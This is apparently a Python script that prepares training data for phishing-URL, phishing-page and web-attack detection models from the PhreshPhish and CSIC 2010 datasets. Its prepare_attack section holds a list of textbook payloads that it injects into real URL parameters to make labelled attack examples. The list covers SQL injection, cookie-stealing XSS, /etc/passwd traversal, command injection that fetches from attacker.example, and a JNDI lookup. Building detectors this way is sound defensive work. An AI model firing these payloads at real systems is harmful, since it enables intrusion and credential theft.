"""
Builds the train / validation / test files for the three new tasks, in the same
format as the email data (columns: subject, body, label, dataset_name), so the
same training and evaluation code can be reused unchanged.

  url  - layer 1: PhreshPhish web addresses (English pages)
         subject = scheme + host, body = path  (e.g. "https://x.com" | "/login")
  page - layer 3: PhreshPhish page title + visible text (made in Google Colab, no HTML)
         subject = page title, body = visible text
  sqli - CSIC 2010 web requests (normal vs attack)
         subject = method + path, body = decoded query / POST parameters

PhreshPhish keeps its OFFICIAL test split (later in time, de-duplicated by its
authors) so results compare with the paper; 15% of its official train split
becomes our validation set (stratified by label). CSIC 2010 is split 70/15/15
(stratified, seed 42), like the email data.

usage:  python src/prepare_new_data.py --task url|page|sqli
"""
import argparse
import glob
import json
import re
import sys
from pathlib import Path
from urllib.parse import unquote_plus, urlsplit

import pandas as pd
from sklearn.model_selection import train_test_split

sys.path.insert(0, str(Path(__file__).resolve().parent))
import config as C  # noqa: E402

RAW = C.RAW_DIR
COLS = ["subject", "body", "label", "dataset_name", "kind"]


# -----------------------------------------------------------------------------
# split_url()
# Splits a web address into the two parts the models read as a pair:
# "https://login.example.com" and "/path?query".
# -----------------------------------------------------------------------------
def split_url(url: str) -> tuple[str, str]:
    try:
        p = urlsplit(url.strip())
        host = f"{p.scheme}://{p.netloc}" if p.netloc else url.strip()
        # Query (?...) and fragment (#...) are left out on purpose: in PhreshPhish no
        # benign URL has a query string (0% vs 7.6% of phishing URLs), so a model
        # would learn "has ? -> phishing" and flag normal search links. Attacks
        # inside the query are handled separately by the sqli task and the rules.
        return host, (p.path or "/")[:2000]
    except ValueError:
        return url[:300], "/"


# -----------------------------------------------------------------------------
# load_phreshphish_meta()
# Reads the URL/label/lang columns downloaded from Hugging Face (no HTML) and
# keeps the English pages. label: 'phish' -> 1, 'benign' -> 0.
# -----------------------------------------------------------------------------
def load_phreshphish_meta() -> pd.DataFrame:
    files = sorted(glob.glob(str(RAW / "phreshphish_urls" / "*.parquet")))
    df = pd.concat(pd.read_parquet(f).assign(official_split=Path(f).name.split("-")[0]) for f in files)
    df = df[df["lang"] == "en"].copy()
    df["label"] = (df["label"] == "phish").astype(int)
    return df.reset_index(drop=True)


# -----------------------------------------------------------------------------
# official_splits()
# Official test split -> test; official train -> 85% train / 15% validation.
# Rows whose URL also appears in the test split are dropped from train/val so
# no address is seen in training and testing.
# -----------------------------------------------------------------------------
def official_splits(df: pd.DataFrame, key: str) -> dict:
    test = df[df["official_split"] == "test"]
    trainval = df[df["official_split"] == "train"]
    leak = trainval[key].isin(set(test[key]))
    trainval = trainval[~leak]
    train, val = train_test_split(trainval, test_size=0.15, stratify=trainval["label"],
                                  random_state=C.SEED)
    return {"train": train, "val": val, "test": test, "dropped_overlap_with_test": int(leak.sum())}


# -----------------------------------------------------------------------------
# add_email_rehearsal()
# Adds a stratified sample (by label and source corpus) of the EMAIL train and
# validation data to the task's train and validation sets, so the new models keep
# their email skill. The email test set is left out (it is used for testing only).
# -----------------------------------------------------------------------------
def add_email_rehearsal(parts: dict, task: str) -> dict:
    for name, n in [("train", C.EMAIL_REHEARSAL_TRAIN), ("val", C.EMAIL_REHEARSAL_VAL)]:
        if not n:                      # rehearsal switched off: task rows only
            parts[name] = parts[name].assign(kind=task)
            continue
        em = pd.read_csv(C.DATA_DIR / "processed" / f"{name}.csv", keep_default_na=False)
        strata = em["label"].astype(str) + "_" + em["dataset_name"]
        em, _ = train_test_split(em, train_size=min(n, len(em) - 1), stratify=strata, random_state=C.SEED)
        em = em.assign(kind="email")
        parts[name] = pd.concat([parts[name].assign(kind=task), em[COLS]], ignore_index=True)
    parts["test"] = parts["test"].assign(kind=task)
    return parts


def save(parts: dict, out_dir: Path, extra: dict):
    out_dir.mkdir(parents=True, exist_ok=True)
    report = {"task": extra.pop("task"), **extra}
    parts = add_email_rehearsal(dict(parts), report["task"])
    for name in ["train", "val", "test"]:
        d = parts[name][COLS].reset_index(drop=True)
        d.to_csv(out_dir / f"{name}.csv", index=False)
        report[name] = {"rows": int(len(d)), "legitimate": int((d.label == 0).sum()),
                        "positive": int((d.label == 1).sum()),
                        "of_which_email_rows": int((d.kind == "email").sum())}
    (out_dir / "data_report.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
    print(json.dumps(report, indent=2))


# -----------------------------------------------------------------------------
# prepare_url() - layer 1
# -----------------------------------------------------------------------------
def prepare_url():
    df = load_phreshphish_meta()
    n_raw = len(df)
    df = df.drop_duplicates("url")
    df[["subject", "body"]] = df["url"].apply(lambda u: pd.Series(split_url(u)))
    df["dataset_name"] = "phreshphish"
    parts = official_splits(df, "url")
    save(parts, C.DATA_DIR / "processed_url",
         {"task": "url", "source": "PhreshPhish (Hugging Face phreshphish/phreshphish, CC BY 4.0), English pages",
          "rows_english": n_raw, "dropped_duplicate_urls": n_raw - len(df),
          "dropped_overlap_with_test": parts["dropped_overlap_with_test"]})


# -----------------------------------------------------------------------------
# prepare_page() - layer 3 (needs the Colab output in data/raw/phreshphish_text)
# Works file by file so the ~2 GB of page text never has to sit in memory at once:
#   pass 1 keeps only a 64-bit fingerprint of each page's (title, text) to find
#          empty pages, conflicting labels, duplicates and train/test overlap;
#   pass 2 streams the kept pages into train / val / test CSV files.
# -----------------------------------------------------------------------------
def prepare_page():
    meta = load_phreshphish_meta()[["sha256", "url", "official_split", "label"]]
    files = sorted(glob.glob(str(RAW / "phreshphish_text" / "*.parquet")))
    if not files:
        raise FileNotFoundError("Put the Colab output files in data/raw/phreshphish_text/")

    def joined(f, cols):
        t = pd.read_parquet(f, columns=cols)
        t = t.merge(meta, on="sha256", how="inner")
        return t[(t["ok"] == 1) & (t["text"].str.len() + t["title"].str.len() >= 20)]

    # pass 1: fingerprints only
    keys, n_raw = [], 0
    for f in files:
        n_raw += len(pd.read_parquet(f, columns=["sha256"]))
        t = joined(f, ["sha256", "ok", "title", "text"])
        k = pd.util.hash_pandas_object(t["title"].str.lower() + "|" + t["text"].str.lower(), index=False)
        keys.append(pd.DataFrame({"sha256": t["sha256"].values, "key": k.values,
                                  "label": t["label"].values, "official_split": t["official_split"].values}))
    df = pd.concat(keys, ignore_index=True)
    n_kept = len(df)
    conflicting = df.groupby("key")["label"].transform("nunique") > 1
    df = df[~conflicting]
    before = len(df)
    df = df.drop_duplicates("key")
    parts = official_splits(df, "key")
    split_of = pd.concat([parts[n][["sha256"]].assign(split=n) for n in ["train", "val", "test"]])

    # pass 2: stream the text into the split files
    out = C.DATA_DIR / "processed_page"
    out.mkdir(parents=True, exist_ok=True)
    for n in ["train", "val", "test"]:
        for suffix in ["", "_features"]:
            (out / f"{n}{suffix}.csv").unlink(missing_ok=True)
    feats = None
    counts = {n: {"rows": 0, "legitimate": 0, "positive": 0} for n in ["train", "val", "test"]}
    for f in files:
        cols = pd.read_parquet(f, columns=None).columns
        feats = [c for c in cols if c.startswith(("n_", "has_", "external_", "meta_", "html_"))]
        t = joined(f, ["sha256", "ok", "title", "text"] + feats).merge(split_of, on="sha256", how="inner")
        t = t.assign(subject=t["title"], body=t["text"], dataset_name="phreshphish", kind="page")
        for n, g in t.groupby("split"):
            first = not (out / f"{n}.csv").exists()
            g[COLS].to_csv(out / f"{n}.csv", mode="a", header=first, index=False)
            g[["sha256", "url", "label"] + feats].to_csv(out / f"{n}_features.csv", mode="a", header=first, index=False)
            counts[n]["rows"] += len(g); counts[n]["positive"] += int(g["label"].sum())
            counts[n]["legitimate"] += int((g["label"] == 0).sum())
    report = {"task": "page", "source": "PhreshPhish page title + visible text (extracted in Colab, HTML discarded)",
              "rows_english_pages": n_raw, "dropped_empty_or_unparsed": n_raw - n_kept,
              "dropped_conflicting_label_rows": int(conflicting.sum()),
              "dropped_duplicates": before - len(df),
              "dropped_overlap_with_test": parts["dropped_overlap_with_test"], **counts}
    (out / "data_report.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
    print(json.dumps(report, indent=2))


# -----------------------------------------------------------------------------
# prepare_sqli() - CSIC 2010
# -----------------------------------------------------------------------------
def parse_request(req: str) -> tuple[str, str, str]:
    """Returns (method, path, decoded parameters) from one raw HTTP request."""
    head, _, post_body = req.partition("\n\n")
    first = head.split("\n", 1)[0].split(" ")
    method, url = (first[0], first[1]) if len(first) >= 2 else ("GET", head)
    p = urlsplit(url)
    params = p.query
    if post_body.strip():
        params = (params + "&" if params else "") + post_body.strip()
    return method, p.path, unquote_plus(params)


def prepare_sqli():
    from url_attack_rules import check_url
    files = sorted(glob.glob(str(RAW / "csic2010_mirror" / "*.parquet")))
    df = pd.concat(pd.read_parquet(f) for f in files)
    n_raw = len(df)
    parsed = df["request"].apply(parse_request)
    df["subject"] = [f"{m} {p}" for m, p, _ in parsed]
    df["body"] = [q for _, _, q in parsed]
    df["label"] = (df["label"] == "Anomalous").astype(int)
    df["dataset_name"] = "csic2010"
    df["k"] = df["subject"] + "?" + df["body"]
    nun = df.groupby("k")["label"].transform("nunique") > 1
    df = df[~nun]
    before = len(df)
    df = df.drop_duplicates("k")
    rules = df.apply(lambda r: check_url(r["subject"].split(" ", 1)[-1], r["body"])["categories"], axis=1)
    df["rule_sqli"] = rules.apply(lambda c: int("SQL injection" in c))
    train, tmp = train_test_split(df, test_size=0.30, stratify=df["label"], random_state=C.SEED)
    val, test = train_test_split(tmp, test_size=0.50, stratify=tmp["label"], random_state=C.SEED)
    rule_stats = {
        "attacks_with_sqli_rule": int(df.loc[df.label == 1, "rule_sqli"].sum()),
        "attacks_total": int((df.label == 1).sum()),
        "normal_with_sqli_rule (false alarms)": int(df.loc[df.label == 0, "rule_sqli"].sum()),
    }
    save({"train": train, "val": val, "test": test}, C.DATA_DIR / "processed_sqli",
         {"task": "sqli", "source": "CSIC 2010 HTTP dataset (Hugging Face mirror b1nch3f/csic-dataset)",
          "rows_raw": n_raw, "dropped_conflicting_label_rows": int(nun.sum()),
          "dropped_duplicates": before - len(df), "sqli_rule_check": rule_stats})


# -----------------------------------------------------------------------------
# prepare_attack() - attack models retrained with REAL website parameters
# The CSIC-only models (task sqli) learned requests to one fictional shop and call
# almost any real parameter an attack. This set adds real parameters:
#   * normal (0): the parameters (?a=1&b=2) of real PhreshPhish web addresses;
#     they lure people, but they are not attacks on the website
#   * attack (1): the same real parameters with one value replaced by an attack
#     payload, so the model must learn the payload, not "which website is this"
# Payloads come from the CSIC attacks (values with code characters) plus a short
# list of textbook payloads for the 13 attack types. CSIC train/val/test stay as
# they were (same 5,150 test requests). A separate test_real.csv uses addresses from
# the official PhreshPhish TEST split and CSIC TEST payloads not seen in training.
# -----------------------------------------------------------------------------
CODE_CHARS = re.compile(r"['\"<>;(){}|`*\\]|\$[({]|\.\./|%00|\x00|--")
PARAM_SPLIT = re.compile(r"&(?=[^&=]{1,60}=)")
TEXTBOOK_PAYLOADS = [
    "' OR '1'='1", "1' OR 1=1 --", "admin'--", "1; DROP TABLE users", "1 UNION SELECT username, password FROM users",
    "' AND SLEEP(5)--", "1' AND extractvalue(1,concat(0x7e,version()))--", "') OR ('a'='a",
    "<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>", "<svg onload=alert(document.cookie)>",
    "javascript:alert(1)", "<iframe src=javascript:alert(1)>",
    "../../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "/etc/passwd%00", "....//....//etc/passwd",
    "; cat /etc/passwd", "| whoami", "`id`", "$(curl http://attacker.example/x)", "&& ping -c 3 127.0.0.1",
    "{{7*7}}", "${7*7}", "<%= 7*7 %>", "${jndi:ldap://attacker.example/a}", "<!--#exec cmd=\"ls\"-->",
    "*)(uid=*))(|(uid=*", "' or count(/*)=1 or '1'='1", "http://attacker.example/shell.txt?",
    "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>",
    "{\"$ne\": null}", "[$gt]=", "%s%s%s%s%n", "%x%x%x%x", "A" * 600, "x\r\nSet-Cookie: session=evil",
]


def split_params(body: str) -> list[list[str]]:
    return [kv.split("=", 1) if "=" in kv else [kv, ""] for kv in PARAM_SPLIT.split(body) if kv]


def csic_payloads(part: pd.DataFrame) -> list[str]:
    vals = set()
    for b in part.loc[part.label == 1, "body"]:
        for k, v in split_params(b):
            if CODE_CHARS.search(v) and len(v) < 600:
                vals.add(v)
    return sorted(vals)


def inject(body: str, payload: str, rng) -> str:
    kv = split_params(body)
    if not kv:
        return f"id={payload}"
    i = rng.integers(len(kv))
    kv[i] = [kv[i][0], payload]
    return "&".join(f"{k}={v}" for k, v in kv)


def prepare_attack():
    import numpy as np
    rng = np.random.default_rng(C.SEED)
    csic = {n: pd.read_csv(C.DATA_DIR / "processed_sqli" / f"{n}.csv", keep_default_na=False)
            for n in ["train", "val", "test"]}
    pay = {n: csic_payloads(csic[n]) for n in csic}
    seen = set(pay["train"]) | set(pay["val"]) | set(TEXTBOOK_PAYLOADS)
    pay["test"] = [v for v in pay["test"] if v not in seen]          # held-out payloads only
    pay["train"] = pay["train"] + TEXTBOOK_PAYLOADS
    pay["val"] = pay["val"] + TEXTBOOK_PAYLOADS

    meta = load_phreshphish_meta()
    parts = [urlsplit(u) for u in meta["url"]]
    meta = meta.assign(subject=[f"GET {p.path or '/'}" for p in parts],
                       body=[unquote_plus(p.query) for p in parts])
    meta = meta[meta["body"].str.len() > 0].drop_duplicates(["subject", "body"])
    real_test = meta[meta["official_split"] == "test"]
    real_tr = meta[meta["official_split"] == "train"]
    real_test = real_test[~real_test["body"].isin(set(real_tr["body"]))]   # no query seen in training
    queries = real_tr["body"].unique()
    rng.shuffle(queries)
    val_q = set(queries[: int(0.15 * len(queries))])
    real = {"train": real_tr[~real_tr["body"].isin(val_q)], "val": real_tr[real_tr["body"].isin(val_q)],
            "test": real_test}

    def build(n, copies):
        normal = real[n][["subject", "body"]].assign(label=0)
        att = []
        for _ in range(copies):
            pl = rng.choice(pay[n], size=len(normal))
            att.append(normal.assign(body=[inject(b, p, rng) for b, p in zip(normal["body"], pl)], label=1))
        return pd.concat([normal] + att).assign(dataset_name="real_params", kind="sqli")

    out = C.DATA_DIR / "processed_attack"
    parts_out = {"train": pd.concat([csic["train"], build("train", 1)]).sample(frac=1, random_state=C.SEED),
                 "val": pd.concat([csic["val"], build("val", 1)]),
                 "test": csic["test"]}
    test_real = build("test", 1)
    save(parts_out, out, {"task": "attack",
         "source": "CSIC 2010 (as in task sqli) + real PhreshPhish parameters, normal and with an injected payload",
         "payloads": {n: len(v) for n, v in pay.items()},
         "real_rows": {n: int(len(real[n])) for n in real}})
    test_real[COLS].to_csv(out / "test_real.csv", index=False)
    print("test_real:", len(test_real), "rows,", int(test_real.label.sum()), "with a held-out payload")


# -----------------------------------------------------------------------------
# prepare_web() - experiment: one model for all three web tasks
# Joins the prepared url, page and sqli splits (task rows only); each row keeps
# its kind, so it is still cut to its own length (64 / 256 / 128 tokens).
# -----------------------------------------------------------------------------
def prepare_web():
    out = C.DATA_DIR / "processed_web"
    out.mkdir(parents=True, exist_ok=True)
    report = {"task": "web", "source": "processed_url + processed_page + processed_sqli (task rows only)"}
    for name in ["train", "val", "test"]:
        parts = [pd.read_csv(C.DATA_DIR / f"processed_{t}" / f"{name}.csv", keep_default_na=False)
                 for t in ["url", "page", "sqli"]]
        d = pd.concat([x[x["kind"] != "email"] for x in parts], ignore_index=True)[COLS]
        d.to_csv(out / f"{name}.csv", index=False)
        report[name] = {"rows": int(len(d)), **{k: int(v) for k, v in d["kind"].value_counts().items()}}
    (out / "data_report.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
    print(json.dumps(report, indent=2))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--task", required=True, choices=["url", "page", "sqli", "attack", "web"])
    {"url": prepare_url, "page": prepare_page, "sqli": prepare_sqli, "attack": prepare_attack, "web": prepare_web}[ap.parse_args().task]()
